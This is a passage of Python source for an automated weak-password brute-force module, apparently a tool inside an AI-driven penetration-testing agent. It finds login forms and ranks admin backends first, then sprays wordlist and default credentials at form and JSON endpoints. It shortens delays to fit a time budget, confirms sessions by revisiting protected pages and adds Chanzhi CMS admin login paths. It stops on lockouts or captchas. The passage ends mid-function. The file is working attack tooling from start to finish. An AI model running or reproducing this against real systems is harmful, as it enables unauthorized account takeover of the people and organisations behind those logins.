"""弱口令与字典爆破（服务端确定性探测）。

为什么单独成模块：Planner 只会"试一组默认口令，失败即停"，既不会读内置字典，
也不会按产品指纹挑候选，更不会在账号锁定/出验证码时停下来改问用户——于是
后台明明能爆破却打不进去。这里把「选候选 → 发登录请求 → 判成功/判锁定/判验证码
→ 记账」做成确定性能力，Planner 只负责调用与解读（工具返回 probe 文本）。

三层候选（顺序即尝试顺序，去重后截断）：
  1. product：`knowledge/reference/default-creds.yaml` 里该产品的出厂默认口令
  2. small  ：通用弱口令 + 内置字典前 N 组（默认 50 组，0.4s 间隔 ≈ 20s）
  3. medium ：内置字典扩到 500 组（需显式传 mode="medium"，约 3.5 分钟）

安全边界：默认只跑 small；命中中间件/后台且返回 429/锁定提示立刻停并回传
`stop="locked"`，由 Planner 生成 ask_user 卡点；不做撞库、不读外部泄露库。
"""

from __future__ import annotations

import os
import re
import time
from pathlib import Path
from typing import Any, Dict, Iterable, List, Optional, Sequence, Tuple
from urllib.parse import urljoin, urlsplit

import structlog

logger = structlog.get_logger(__name__)

try:  # 项目已依赖 pyyaml；缺了也不能让工具崩
    import yaml
except Exception:  # noqa: BLE001
    yaml = None

_CRED_DB = Path(__file__).resolve().parent / "knowledge" / "reference" / "default-creds.yaml"
_cache: Dict[str, Any] = {}

# 字典库默认位置：随仓库分发的内置字典（deepagent/knowledge/reference/wordlists），
# WORDLIST_DIR 环境变量可覆盖。2026-12-04 起不再依赖外部 E: 路径。
_DEFAULT_WORDLIST_DIR = str(
    Path(__file__).resolve().parent / "knowledge" / "reference" / "wordlists"
)

# 用户名/口令字典文件（按"命中率从高到低"取，前缀数字小的是高频弱口令）
_USER_FILES = ("CN_username3000.txt", "CN_username1W.txt")
_PASS_FILES = ("password.txt", "StrongPassword.txt", "passwd-EN-Top10000.txt", "3-5w.txt")

_MODE_LIMITS = {"product": 12, "small": 50, "medium": 500, "large": 2000}
_HARD_MAX = 2000

# 一次 cred_spray 调用的时间预算（秒）。工具层有整体超时（约 300s），
# 而 900 组 × 0.4s = 360s 会直接把整次调用跑超时、一组结果都拿不回来
# （2026-11-28 远程靶场实测）。这里按"候选数"反推间隔，保证总耗时可控。
_TIME_BUDGET = 220.0

# 后台登录口优先级：同一个站常同时有会员登录与后台登录，爆破要先打后台
# （会员登录打中也没法进后台，2026-11-28 实测首轮 900 次全打在会员登录上）。
_ADMIN_PRIORITY_RE = re.compile(r"(admin|manage|console|system|backend|operator)", re.I)
_MEMBER_PRIORITY_RE = re.compile(r"(^|[/?&])(m=user|user-login|member|passport|register|signup)\b", re.I)

# 登录面判定：表单动作可以是后台首页（提交到 /admin.php?m=user&f=login），
# 但"登录语义路径"要更严——/admin.php 只是后台入口，不能当成登录口去爆破。
_LOGIN_HINT_RE = re.compile(r"(login|signin|sign-in|logon|auth|session|passport|admin|manage|console)", re.I)
_LOGIN_STRONG_RE = re.compile(r"(login|signin|sign-in|logon|passport|session|auth)", re.I)
_LOGIN_DENY_RE = re.compile(r"(logout|signout|sign-out|register|signup|sign-up|forget|reset)", re.I)
_USER_FIELD_RE = re.compile(r"^(user|username|uname|name|account|email|login|uid|userid|loginname|emailname)$", re.I)
_PASS_FIELD_RE = re.compile(r"^(pass|password|passwd|pwd|userpass|userpassword|passcode|secret)$", re.I)
_CAPTCHA_FIELD_RE = re.compile(r"(captcha|verify|vcode|seccode|checkcode|validcode|code)", re.I)

# 字段名找不到时按这套顺序猜（覆盖国内 CMS/框架的主流命名）
_DEFAULT_USER_FIELDS = ("username", "user", "name", "account", "email", "uname")
_DEFAULT_PASS_FIELDS = ("password", "passwd", "pwd", "pass")


def _load_db() -> Dict[str, Any]:
    if "db" in _cache:
        return _cache["db"]
    db: Dict[str, Any] = {}
    try:
        if yaml is not None and _CRED_DB.exists():
            db = yaml.safe_load(_CRED_DB.read_text(encoding="utf-8")) or {}
    except Exception as e:  # noqa: BLE001
        db = {"_error": str(e)[:200]}
    _cache["db"] = db if isinstance(db, dict) else {}
    return _cache["db"]


def _pairs(raw: Any) -> List[Tuple[str, str]]:
    out: List[Tuple[str, str]] = []
    for item in (raw or []):
        if isinstance(item, (list, tuple)) and len(item) >= 2:
            u, p = str(item[0]).strip(), str(item[1]).strip()
        elif isinstance(item, dict):
            u = str(item.get("user") or item.get("username") or "").strip()
            p = str(item.get("pass") or item.get("password") or "").strip()
        else:
            continue
        if u and p:
            out.append((u, p))
    return out


def _wordlist_dir() -> Path:
    return Path(os.environ.get("WORDLIST_DIR") or _DEFAULT_WORDLIST_DIR)


def _read_list(
    files: Sequence[str], limit: int, base: Optional[Path] = None
) -> List[str]:
    """从字典库读前 limit 行（去掉空行/注释），文件缺失或不可读就跳过。

    base 显式传入时不碰进程默认目录——load_creds(wordlist_dir=...) 曾经直接改
    模块级 _DEFAULT_WORDLIST_DIR，测试里一次调用就会把后续所有调用带偏
    （2026-12-04 全量测试暴露：test_cred_spray 的临时目录泄漏进 test_creds_bundled）。
    """
    out: List[str] = []
    base = base or _wordlist_dir()
    for name in files:
        if len(out) >= limit:
            break
        path = base / name
        try:
            with path.open("r", encoding="utf-8", errors="ignore") as fh:
                for line in fh:
                    s = line.strip()
                    if not s or s.startswith(("#", "//")):
                        continue
                    out.append(s)
                    if len(out) >= limit:
                        break
        except Exception:  # noqa: BLE001
            continue
    return out


def load_creds(
    mode: str = "small",
    product: str = "",
    wordlist_dir: Optional[str] = None,
    extra: Optional[Iterable[Sequence[str]]] = None,
) -> List[Tuple[str, str]]:
    """按模式返回候选 (user, pass) 列表（已去重、已截断）。"""
    base = Path(wordlist_dir) if wordlist_dir else _wordlist_dir()
    mode = (mode or "small").strip().lower()
    limit = _MODE_LIMITS.get(mode, _MODE_LIMITS["small"])
    db = _load_db()

    out: List[Tuple[str, str]] = []
    seen = set()

    def _add(pairs: Iterable[Sequence[str]]) -> None:
        for u, p in pairs:
            key = (u.lower(), p)
            if key in seen:
                continue
            seen.add(key)
            out.append((str(u), str(p)))

    _prod = (product or "").strip().lower()
    products = db.get("products") if isinstance(db.get("products"), dict) else {}
    if mode == "product":
        for name, creds in products.items():
            if _prod and (name in _prod or _prod in name):
                _add(_pairs(creds))
        _add(_pairs(db.get("generic"))[:5])
    else:
        # 非 product 模式：先试产品默认（最多 6 组），吃满命中率最高的部分
        if _prod:
            for name, creds in products.items():
                if name in _prod or _prod in name:
                    _add(_pairs(creds)[:6])
        _add(_pairs(db.get("generic")))
        if limit > len(out):
            users = _read_list(_USER_FILES, 4, base=base) or ["admin"]
            passes = _read_list(_PASS_FILES, limit - len(out), base=base)
            if not passes:  # 字典库缺失时至少保住通用口令
                passes = [p for _, p in _pairs(db.get("generic"))]
            for p in passes:
                _add([(users[0], p)])
                if len(out) >= limit:
                    break
    if extra:
        _add(_pairs(list(extra)))
    return out[: min(limit, _HARD_MAX)]


def find_login_targets(surface: Optional[Dict[str, Any]], limit: int = 4,
                       product: str = "") -> List[Dict[str, Any]]:
    """从归一化 surface 里挑出登录口（表单优先，其次登录语义路径）。

    注意：surface 里的 form.action / route.url 常是**相对路径**（`/index.php?m=user&f=login`），
    必须用 target 拼成绝对 URL——否则 http client 拿不到 host，每次请求都返回 status=0，
    50 组口令全部"没反应"（2026-11-27 本地 28935 实测踩到）。
    """
    surface = surface if isinstance(surface, dict) else {}
    base = str(surface.get("target") or surface.get("url") or "").strip()

    def _abs(u: str) -> str:
        u = str(u or "").strip()
        if not u:
            return ""
        if u.startswith(("http://", "https://")):
            return u
        if not base:
            return u
        # 用 origin 拼，而不是拿"页面 URL"当目录：surface["target"] 常常是
        # `http://h/wp-login.php`，直接 urljoin 会得到
        # `http://h/wp-login.php/wp-login.php`（2026-11-30 框架 mock 实测）。
        try:
            sp = urlsplit(base if base.startswith(("http://", "https://")) else "http://" + base)
            origin = f"{sp.scheme}://{sp.netloc}"
            return urljoin(origin + "/", u.lstrip("/"))
        except Exception:  # noqa: BLE001
            return u

    targets: List[Dict[str, Any]] = []

    for form in (surface.get("forms") or []):
        if not isinstance(form, dict):
            continue
        action = _abs(str(form.get("action") or ""))
        if not action or _LOGIN_DENY_RE.search(action):
            continue
        params = [str(p) for p in (form.get("params") or []) if str(p).strip()]
        uf = next((p for p in params if _USER_FIELD_RE.match(p)), "")
        pf = next((p for p in params if _PASS_FIELD_RE.match(p)), "")
        if not pf and not _LOGIN_HINT_RE.search(action):
            continue
        captcha = any(_CAPTCHA_FIELD_RE.search(p) for p in params)
        targets.append({
            "url": action,
            "method": str(form.get("method") or "POST").upper(),
            "user_field": uf or "username",
            "pass_field": pf or "password",
            "fields": params,
            "has_captcha": captcha,
            "source": "form",
        })

    if len(targets) < limit:
        seen = {t["url"] for t in targets}
        for route in (surface.get("routes") or []):
            if not isinstance(route, dict) or len(targets) >= limit:
                break
            url = _abs(str(route.get("url") or ""))
            if not url or url in seen or not _LOGIN_STRONG_RE.search(url):
                continue
            if _LOGIN_DENY_RE.search(url):
                continue
            targets.append({
                "url": url,
                "method": "POST",
                "user_field": "username",
                "pass_field": "password",
                "fields": [],
                "has_captcha": False,
                "source": "route",
            })
            seen.add(url)
    def _priority(t: Dict[str, Any]) -> int:
        """登录口排序分：后台入口优先，会员/注册入口靠后，无验证码略微优先。

        只影响顺序不影响是否尝试——真正的取舍由调用方的 max_targets 决定。
        注意 surface 里 forms 的插入顺序是"页面出现顺序"，不是"值得先打的程度"，
        直接取 targets[0] 常常拿到前台会员登录（打中了也进不了后台）。
        """
        u = str(t.get("url") or "")
        score = 0
        if _ADMIN_PRIORITY_RE.search(u):
            score += 5
        if _MEMBER_PRIORITY_RE.search(u):
            score -= 3
        if not t.get("has_captcha"):
            score += 1
        return score

    if targets:
        targets = sorted(targets, key=_priority, reverse=True)
    # Layer 4：已知产品的登录口知识优先（后台入口排前），启发式结果补足
    if product:
        try:
            from . import login_surfaces as _ls
            targets = _ls.merge_targets(
                targets, _ls.known_targets(surface, product, limit=limit),
                limit=max(1, limit))
        except Exception:  # noqa: BLE001
            pass
    return targets[: max(1, limit)]


def _text(resp: Dict[str, Any]) -> str:
    return str(resp.get("text") or "")


def _hit_any(text: str, words: Sequence[str]) -> str:
    low = text.lower()
    for w in words:
        if str(w).lower() in low:
            return str(w)
    return ""


def _hints(kind: str) -> List[str]:
    db = _load_db()
    raw = db.get(kind)
    return [str(x) for x in raw] if isinstance(raw, list) else []


def _success_hints() -> List[str]:
    return _hints("success_hints") or ["退出", "logout", "控制台", "欢迎您", "dashboard", "个人信息"]


def _lock_hints() -> List[str]:
    return _hints("lock_hints") or ["锁定", "次数过多", "稍后再试", "too many", "locked", "rate limit"]


_LOGIN_FORM_RE = re.compile(
    r"(type\s*=\s*[\"']?password|name\s*=\s*[\"']?(?:password|passwd|pwd|userpass)"
    r"|请输入密码|登录密码|用户登录|账号登录)",
    re.I,
)


def _is_login_page(text: str) -> bool:
    """判断页面是不是"要你再登录一次"的页面。

    2026-11-27 教训：不能只看是否出现"登录"两个字——后台首页常写"退出登录"，
    会被误判成登录页；反过来"请输入密码"这类表单特征才是硬证据。
    """
    t = str(text or "")
    if not t.strip():
        return False
    if _hit_any(t, _success_hints()):
        return False  # 有"退出/欢迎您/控制台"就说明已经在会话里
    if _LOGIN_FORM_RE.search(t):
        return True
    low = t.lower()
    return any(k in low for k in ("password", "密码", "登录", "login", "signin"))


def _redirect_is_login(loc: str) -> bool:
    """302 的 Location 指向登录页/错误页时，这次登录不算成功。"""
    tail = str(loc or "").split("?")[0].rstrip("/").rsplit("/", 1)[-1].lower()
    return bool(re.search(r"(login|signin|sign-in|logon|error|fail|denied|logout)", tail))


def _verify_candidates(
    base: str,
    login_url: str,
    location: str = "",
    extra: Optional[Sequence[str]] = None,
) -> List[str]:
    """回访验证该打哪些地址 —— 只取目标自己给出的证据，不写任何产品的后台路径。

    顺序：
      1. 登录响应的 ``Location``（服务器自己说"登录成功后去哪"，最硬的证据）；
      2. 登录页的上级目录（``/admin/login.php`` → ``/admin/``，从目标 URL 形状推，不是产品表）；
      3. 测绘阶段被 3xx/401/403 拦下的入口（``verify_paths``，说明它需要登录）；
      4. 登录页自身（登录成功后通常会被重定向走）。

    旧实现写死 ``/admin.php?m=admin&f=index``、``/admin/``、``/manage/`` —— 那是把
    某个 CMS 的后台路径写进工具层，换目标即失效（2026-11-29 用户要求撤掉）。
    """
    out: List[str] = []

    def _add(u: str) -> None:
        u = str(u or "").strip()
        if not u:
            return
        if not u.lower().startswith(("http://", "https://")):
            if not base:
                return
            u = base.rstrip("/") + ("" if u.startswith("/") else "/") + u
        if u not in out:
            out.append(u)

    if location:
        _add(urljoin(base or str(login_url or ""), location))
    if base:
        try:
            _p = urlsplit(str(login_url or ""))
            _segs = [s for s in (_p.path or "").split("/") if s]
            for _i in range(len(_segs) - 1, 0, -1):
                _add(base + "/" + "/".join(_segs[:_i]) + "/")
        except Exception:  # noqa: BLE001
            pass
    for u in extra or ():
        _add(str(u))
    _add(login_url)
    return out[:6]


def _verify(client: Any, target: Dict[str, Any], session: str, location: str = "",
            extra: Optional[Sequence[str]] = None) -> Dict[str, Any]:
    """回访受保护页面，确认会话真的建立了（只认 200/跳后台，不接受登录页回显）。

    2026-11-27 实测：只看登录响应会让"登录页 200 + 提示文字"或"被踢回登录页"也算命中，
    因此这里的判定和 `nodes/executor.py:_login_verdict` 保持一致：
      · 目标页 200 且不是登录页 → 会话有效；
      · 301/302/303 且 Location 不是登录/错误页 → 会话有效（后台入口自己跳首页的站）；
      · 只有出现登录后特征词、且不是登录页，才作为兜底证据。
    """
    out: Dict[str, Any] = {"ok": False, "status": None, "evidence": "", "url": ""}
    base = ""
    try:
        parts = urlsplit(str(target.get("url") or ""))
        if parts.scheme and parts.netloc:
            base = f"{parts.scheme}://{parts.netloc}"
    except Exception:  # noqa: BLE001
        base = ""

    cands = _verify_candidates(base, str(target.get("url") or ""), location, extra)

    for u in cands:
        try:
            r = client.request("GET", u, session=session, follow=False, label="cred_spray_verify")
        except Exception:  # noqa: BLE001
            continue
        status = int(r.get("status") or 0)
        # 代理错误页不能当"会话有效"的证据（2026-12-01 假阳性）
        try:
            from .proxy_watch import is_proxy_error as _is_proxy_error

            if _is_proxy_error(r):
                out.setdefault("status", status)
                continue
        except Exception:  # noqa: BLE001
            pass
        loc = str((r.get("headers") or {}).get("Location")
                  or (r.get("headers") or {}).get("location") or "")
        body = _text(r)
        if status == 200 and not _redirect_is_login(u) and not _is_login_page(body):
            out.update(ok=True, status=status, url=u,
                       evidence=f"回访 {u} → 200 / {r.get('len')}B（会话有效）"[:300])
            return out
        if status in (301, 302, 303) and loc and not _redirect_is_login(loc):
            out.update(ok=True, status=status, url=u,
                       evidence=f"回访 {u} → {status} → {loc[:80]}（会话有效，跳过后台）"[:300])
            return out
        out.setdefault("status", status)

    # 兜底：回访登录面，只有出现"退出/控制台"等登录后特征且不是登录页才算
    try:
        r = client.request("GET", target["url"], session=session, follow=True,
                           label="cred_spray_verify")
        t = _text(r)
        hit = _hit_any(t, _success_hints())
        out["evidence"] = (f"回访 {target['url']} → {r.get('status')} / {r.get('len')}B"
                           + (f"，命中登录后特征「{hit}」" if hit else ""))[:300]
        out["ok"] = bool(hit) and not _is_login_page(t)
    except Exception as e:  # noqa: BLE001
        out["evidence"] = f"回访失败: {str(e)[:120]}"
    return out


def spray(
    client: Any,
    target: Dict[str, Any],
    creds: Sequence[Tuple[str, str]],
    *,
    delay: float = 0.4,
    max_attempts: int = 50,
    session: str = "cred_spray",
    sleep=time.sleep,
) -> Dict[str, Any]:
    """对单个登录口跑候选口令，返回命中/锁定/验证码与尝试记录。"""
    url = str(target.get("url") or "")
    method = str(target.get("method") or "POST").upper()
    fields = [str(x) for x in (target.get("fields") or []) if str(x).strip()]
    uf = str(target.get("user_field") or "").strip()
    pf = str(target.get("pass_field") or "").strip()
    # 知识库/路由来的登录口常常只带 fields、不带 user_field/pass_field；
    # 若直接退回 username/password，会把 account 这类字段的登录口整轮打空
    # （2026-12-05 本地 28935 实测：admin.php 只认 account，900 组全 status=200 登录页）。
    if not uf:
        uf = next((p for p in fields if _USER_FIELD_RE.match(p)), "") or "username"
    if not pf:
        pf = next((p for p in fields if _PASS_FIELD_RE.match(p)), "") or "password"
    result: Dict[str, Any] = {
        "ok": bool(url), "url": url, "method": method, "session": session,
        "found": False, "stop": "", "attempts": 0, "hit": {},
        "tried": [], "note": "", "probe": "", "evidence": "", "json_body": False,
    }
    if not url:
        result["note"] = "未提供登录口 URL"
        return result
    if not creds:
        result["note"] = "候选口令为空（字典库不可读且无产品默认口令）"
        return result

    base = {}
    try:
        base = client.request("GET", url, session=session, follow=False, label="cred_spray_baseline")
    except Exception:  # noqa: BLE001
        base = {}
    base_status = int(base.get("status") or 0)
    base_len = int(base.get("len") or 0)
    base_text = _text(base)
    if _hit_any(base_text, _lock_hints()):
        result.update(stop="locked", note="登录页本身已提示锁定/风控，未发起爆破")
        return result

    # 基线就拒绝这种请求：不要再拿 900 组口令撞 405/501。
    # 2026-11-30 实测：本地框架 mock 没有登录表单，某个"看起来像登录口"的路径
    # 对 POST 一律 501，cred_spray 仍按 900 组打了 4 分钟，最后报告"未命中"。
    if base_status in (404, 405, 501):
        result.update(stop="unreachable",
                      note=f"登录口基线返回 {base_status}（不接受该请求），未发起爆破")
        return result

    # 路由兜底挑出来的"登录口"未必真是表单页：GET 回来既没有密码输入框、又没有
    # 任何登录语义，就先别打（比盲试 900 组有价值）。表单来源的登录口不在此列。
    _is_json_login = False
    if (str(target.get("source") or "") == "route" and not target.get("fields")
            and not _LOGIN_FORM_RE.search(base_text)
            and not _LOGIN_HINT_RE.search(base_text)):
        # REST/JSON 登录口：按 username/password 约定探一次，避免"0 次尝试就报 unreachable"
        try:
            _probe = client.request(method, url, json_body={uf: "admin", pf: "admin"},
                                    session=session, follow=False, label="cred_spray_probe")
            _pt = _text(_probe)
            _ps = int(_probe.get("status") or 0)
            _hdr = (_probe.get("headers") if isinstance(_probe, dict) else None) or {}
            _ct = str(_hdr.get("content-type") or "") if isinstance(_hdr, dict) else ""
            _jsonish = ("json" in _ct.lower()) or _pt.strip().startswith("{")
            if _ps in (200, 201, 202, 302) and _jsonish and not _LOGIN_FORM_RE.search(_pt):
                _is_json_login = True
                result["json_body"] = True
        except Exception:  # noqa: BLE001
            pass
        if not _is_json_login:
            result.update(stop="unreachable",
                          note="该路径不是登录表单（响应里没有密码输入框、也没有登录语义），"
                               "未发起爆破；请先用 http_request/browser 看清登录接口的真实字段")
            return result

    total = max(1, min(int(max_attempts or 50), _HARD_MAX))
    if delay and float(delay) * total > _TIME_BUDGET:
        # 候选多时自动压缩间隔，避免整次工具调用超时（超时会让"全部未命中"变成"没有任何结果"）
        delay = max(0.02, _TIME_BUDGET / float(total))

    attempts = 0
    zero_streak = 0
    reject_streak = 0
    for user, pwd in list(creds)[: total]:
        attempts += 1
        data = {uf: user, pf: pwd}
        try:
            if _is_json_login:
                r = client.request(method, url, json_body=data, session=session,
                                   follow=False, label="cred_spray")
            else:
                r = client.request(method, url, data=data, session=session, follow=False,
                                   label="cred_spray")
        except Exception as e:  # noqa: BLE001
            result["tried"].append({"user": user, "pass": pwd, "error": str(e)[:120]})
            result["request_errors"] = int(result.get("request_errors") or 0) + 1
            continue
        status = int(r.get("status") or 0)
        text = _text(r)
        length = int(r.get("len") or 0)
        # 代理错误页：既不是"口令错误"也不是"命中"，按网络层失败计数
        # （2026-12-01：Caido 502 页被当成登录失败页，整轮 900 组白烧）
        try:
            from .proxy_watch import is_proxy_error as _is_proxy_error

            if _is_proxy_error(r):
                result["zero_status"] = int(result.get("zero_status") or 0) + 1
                zero_streak += 1
                result["tried"].append({"user": user, "pass": pwd, "status": status,
                                        "len": length, "proxy_error": True})
                if zero_streak >= 5:
                    result.update(stop="unreachable",
                                  note="连续收到代理错误页（请求没有到达目标），提前结束；"
                                       "这不是口令错误")
                    result["attempts"] = attempts
                    break
                continue
        except Exception:  # noqa: BLE001
            pass
        if status == 0:
            result["zero_status"] = int(result.get("zero_status") or 0) + 1
            zero_streak += 1
            result["tried"].append({"user": user, "pass": pwd, "status": 0, "len": length})
            if zero_streak >= 5:
                # 连续 5 次拿不到响应就没必要继续烧时间：大概率是 URL 拼错/目标不可达。
                result.update(stop="unreachable",
                              note=f"连续 {zero_streak} 次请求无响应（status=0），提前结束")
                result["attempts"] = attempts
                break
            continue
        zero_streak = 0
        # 端点直接拒收（405/501 等）：说明这个"登录口"根本不吃表单 POST，
        # 继续撞 900 组只是白烧时间（2026-11-30 实测 4 分钟全是 501）。
        if status in (405, 501):
            reject_streak += 1
            result["tried"].append({"user": user, "pass": pwd, "status": status})
            if reject_streak >= 3:
                result.update(stop="unreachable",
                              note=f"连续 {reject_streak} 次被端点拒收（{status}），"
                                   "该 URL 不接受表单 POST，未继续爆破")
                result["attempts"] = attempts
                break
            continue
        reject_streak = 0
        lock = _hit_any(text, _lock_hints())
        marked = ""
        loc = ""
        if lock or status == 429:
            result.update(stop="locked", hit={"user": user, "pass": pwd, "status": status},
                          evidence=f"第 {attempts} 次尝试触发锁定/风控「{lock or status}」：{text[:160]}")
            result["tried"].append({"user": user, "pass": pwd, "status": status, "lock": True})
            result["attempts"] = attempts
            break
        if status in (301, 302, 303, 307, 308):
            try:
                loc = str((r.get("headers") or {}).get("Location") or (r.get("headers") or {}).get("location") or "")
            except Exception:  # noqa: BLE001
                loc = ""
            if loc and not _redirect_is_login(loc):
                marked = f"登录返回 {status} → {loc[:80]}"
        elif status == 200:
            hit = _hit_any(text, _success_hints())
            if hit and (not _is_login_page(text) or hit in ("退出", "logout", "注销")):
                marked = f"登录返回 200 且命中登录后特征「{hit}」"
            elif base_status and status == base_status and abs(length - base_len) > max(120, int(base_len * 0.2)) \
                    and not _is_login_page(text):
                marked = f"登录返回 200，页面与登录页差异明显（{base_len}B→{length}B）"
        result["tried"].append({"user": user, "pass": pwd, "status": status, "len": length})
        if marked:
            # 命中判定必须经过回访验证：只凭"登录响应看着像成功"会把
            # 登录页回显、被踢回登录页、提示文案都算成命中（2026-11-27 实测）。
            verify = _verify(client, target, session, location=loc,
                             extra=target.get("verify_paths") or ())
            if verify.get("ok"):
                result.update(
                    found=True, stop="found",
                    hit={"user": user, "pass": pwd, "status": status, "len": length,
                         "verified": True,
                         # 登录后被服务器送去/被验证放行的那一页：调用方据此补测绘，
                         # 不要自己猜后台路径
                         "landing": str(verify.get("url") or ""),
                         "location": loc},
                    attempts=attempts, note=marked,
                    evidence=(f"{marked}；{verify.get('evidence') or '回访确认会话有效'}")[:320],
                )
                break
            # 未通过回访：只记候选，继续试下一组（不 false positive）
            result["tried"][-1].update({"verify_failed": True,
                                        "verify": str(verify.get("evidence") or "")[:160]})
            result.setdefault("unverified", []).append(
                {"user": user, "pass": pwd, "status": status, "note": marked,
                 "verify": str(verify.get("evidence") or "")[:160]})
        cap = _hit_any(text, ["验证码", "captcha", "vcode", "请输入验证码"])
        if cap:
            result.update(stop="captcha", attempts=attempts,
                          evidence=f"第 {attempts} 次尝试后出现验证码「{cap}」")
            break
        if delay:
            sleep(delay)

    result.setdefault("attempts", attempts)
    result["attempts"] = attempts
    # 时间预算把字典截断了（2026-12-03 线上靶场实测：1987 组只跑 450 组、268 秒）——
    # 这不能算"字典里没有正确口令"，也不能让服务端下一轮原样再烧一遍。
    # 判据是"实际尝试数 < 字典总组数"（调用方按时间/目标数摊下来的上限比字典小妹）。
    _planned = len(list(creds))
    if not result["found"] and not result["stop"] and 0 < attempts < _planned:
        result["stop"] = "budget"
        result["truncated"] = True
    # 「全打不通」不等于「口令不对」：2026-11-29 实测目标不在白名单时 900 次全 status=0，
    # 旧代码却写成"试完 900 组未命中"，把网络层失败伪装成爆破结论。
    zero_or_err = int(result.get("zero_status") or 0) + int(result.get("request_errors") or 0)
    unreachable = (not result["found"] and attempts >= 3
                   and zero_or_err >= max(3, int(attempts * 0.8)))
    if unreachable and not result["stop"]:
        result["stop"] = "unreachable"
    if result["stop"] == "unreachable":
        result["note"] = (f"共 {attempts} 次尝试中 {zero_or_err} 次请求未拿到响应（status=0/异常），"
                          "这是网络层失败，不是口令错误")
        result["probe"] = (f"弱口令探测失败（{url}）：{attempts} 次尝试中 {zero_or_err} 次无响应"
                           "（status=0）。**结论：目标不可达或 URL 拼接错误，不能判为“弱口令不存在”**；"
                           "请先确认目标 URL 可达（http_request 取首页应返回 200），再重试。")
    if not result["stop"]:
        result["note"] = f"试完 {attempts} 组未命中（未触发锁定/验证码）"
    if result["found"]:
        result["probe"] = (f"弱口令命中：{result['hit'].get('user')} / {result['hit'].get('pass')}"
                           f"（{url}，第 {attempts} 次，status={result['hit'].get('status')}）")
    elif result["stop"] in ("locked", "captcha"):
        result["probe"] = (f"弱口令探测被 {result['stop']} 中断（已试 {attempts} 组，{url}）："
                           f"{result['evidence'][:160]}；继续爆破可能封号/触发风控，需用户确认是否继续")
    elif result["stop"] == "unreachable":
        pass  # note/probe 已在上面写好
    elif result["stop"] == "budget":
        result["note"] = (f"时间预算用完：只试了 {attempts}/{_planned} 组"
                          "（未命中、未触发锁定）")
        result["probe"] = (f"弱口令探测被时间预算截断（{url}）：{_planned} 组候选只试了 {attempts} 组，"
                           "未命中也没锁定。**这不等于字典里没有正确口令**；继续自动跑大概率仍会超时，"
                           "应先向用户要账号/口令，或改用 medium 档做定向继续")
    else:
        result["probe"] = (f"弱口令探测结束（{url}）：试了 {attempts} 组"
                           f"（{result.get('mode') or 'small'}，间隔 {delay}s）"
                           "均未命中，也未触发锁定；可换 medium 字典或转为定向口令猜测")
    return result


_CHANZHI_FRONT_LOGIN = re.compile(r"/index\.php\?(?:.*&)?m=admin&f=login", re.I)
_CHANZHI_BACK_LOGIN = re.compile(r"/admin\.php\?(?:.*&)?m=user&f=login", re.I)


def _login_siblings(targets: Sequence[Dict[str, Any]]) -> List[Dict[str, Any]]:
    """蝉知这类站点前台/后台各有一个登录口：只打中前台会白烧字典。

    2026-12-05 线上 24868 实测：surface 同时给 `/index.php?m=admin&f=login`（前台，
    口令对也只回 200+frontsid）与 `/admin.php?m=user&f=login`（后台，回 301+adminsid），
    `find_login_targets` 选中前者，900 组口令全部作废。这里补一个对称的兄弟登录口，
    让 `spray_surface` 在首选口没命中时仍能打到真正的后台口。
    """
    out: List[Dict[str, Any]] = []
    seen = {str(t.get("url") or "") for t in targets}
    for t in targets or []:
        u = str(t.get("url") or "")
        if not u:
            continue
        try:
            pu = urlsplit(u)
        except Exception:  # noqa: BLE001
            continue
        origin = f"{pu.scheme}://{pu.netloc}"
        path_q = f"{pu.path}?{pu.query}" if pu.query else pu.path
        low = path_q.lower()
        alt = ""
        # 蝉知（及同类 PHP 门户）：后台登录在 /admin.php?m=user&f=login，
        # surface 往往只抓到前台 /index.php?m=admin&f=login 或 /index.php?m=user&f=login。
        # 2026-12-05 线上 24868 实测：只打前台 = 900 组全白烧（前台口令对也只回 200+frontsid）。
        if "f=login" in low and not low.startswith("/admin.php"):
            alt = origin + "/admin.php?m=user&f=login"
        elif "f=login" in low and low.startswith("/admin.php"):
            alt = origin + "/index.php?m=admin&f=login"
        if alt and alt not in seen:
            seen.add(alt)
            out.append({**t, "url": alt, "source": "sibling"})
    return out


# 工具层用这个名字（语义更直白）
probe = spray


def spray_surface(
    client: Any,
    surface: Optional[Dict[str, Any]],
    *,
    mode: str = "small",
    product: str = "",
    delay: float = 0.4,
    max_attempts: int = 50,
    max_targets: int = 3,
    session: str = "cred_spray",
    replay: str = "auto",
) -> Dict[str, Any]:
    """对 surface 里的登录口逐个爆破，返回首个命中或全部结果。"""
    try:
        targets = find_login_targets(surface, limit=max_targets, product=product)
    except TypeError:
        # 兼容只接受 (surface, limit) 的旧实现/测试桩
        targets = find_login_targets(surface, limit=max_targets)
    creds = load_creds(mode=mode, product=product)
    out: Dict[str, Any] = {
        "ok": True, "mode": mode, "product": product or "",
        "candidates": len(creds), "targets": len(targets),
        "results": [], "found": False, "probe": "",
    }
    if not targets:
        out["probe"] = "surface 里没有识别到登录口（无密码表单、也无 login/auth/admin 语义路径）"
        return out
    # 把总尝试次数与时间预算摊到各个登录口：单工具调用必须能在超时前返回，
    # 否则多登录口 × 大字典会整体超时、什么结论都拿不到（2026-11-28 实测）。
    _picked = targets[: max(1, max_targets)]
    # 首选口可能只是前台登录（口令对了也只给前台会话）：补上后台兄弟登录口，
    # 只在前台/后台成对出现时触发（2026-12-05 24868 实测 900 组全烧在前台）。
    _sib = [s for s in _login_siblings(targets) if all(s["url"] != t.get("url") for t in _picked)][:2]
    if _sib:
        logger.info("cred_spray_login_siblings", extra=[s["url"] for s in _sib])
        _picked = _picked + _sib
    # 哪些入口值得回访验证：测绘阶段已经被 3xx / 401 / 403 拦下的页——它们本来
    # 就需要登录，登录后再打一次正好证明会话有效（不用猜任何后台路径）。
    _vp: List[str] = []
    for _r in (surface or {}).get("routes") or []:
        if not isinstance(_r, dict):
            continue
        try:
            _st = int(_r.get("status") or 0)
        except Exception:  # noqa: BLE001
            _st = 0
        if _st in (301, 302, 303, 401, 403) and _r.get("url"):
            _vp.append(str(_r.get("url")))
        if len(_vp) >= 4:
            break
    _per = max(10, int(max_attempts or 50) // max(1, len(_picked)))
    _budget_each = _TIME_BUDGET / float(max(1, len(_picked)))
    _delay = float(delay or 0)
    if _delay and _delay * _per > _budget_each:
        _delay = max(0.02, _budget_each / float(_per))
    for t in _picked:
        if _vp:
            t = {**t, "verify_paths": _vp}
        r = None
        # 优先用 Caido 抓到的**同一张登录表单原文**重放：Cookie/Referer/CSRF/字段编码全部原样，
        # 只替换账号口令的字面量——这是 2026-12-01 之后"爆破走重放"的默认路径。
        if str(replay or "auto").lower() in ("auto", "always", "1", "true"):
            try:
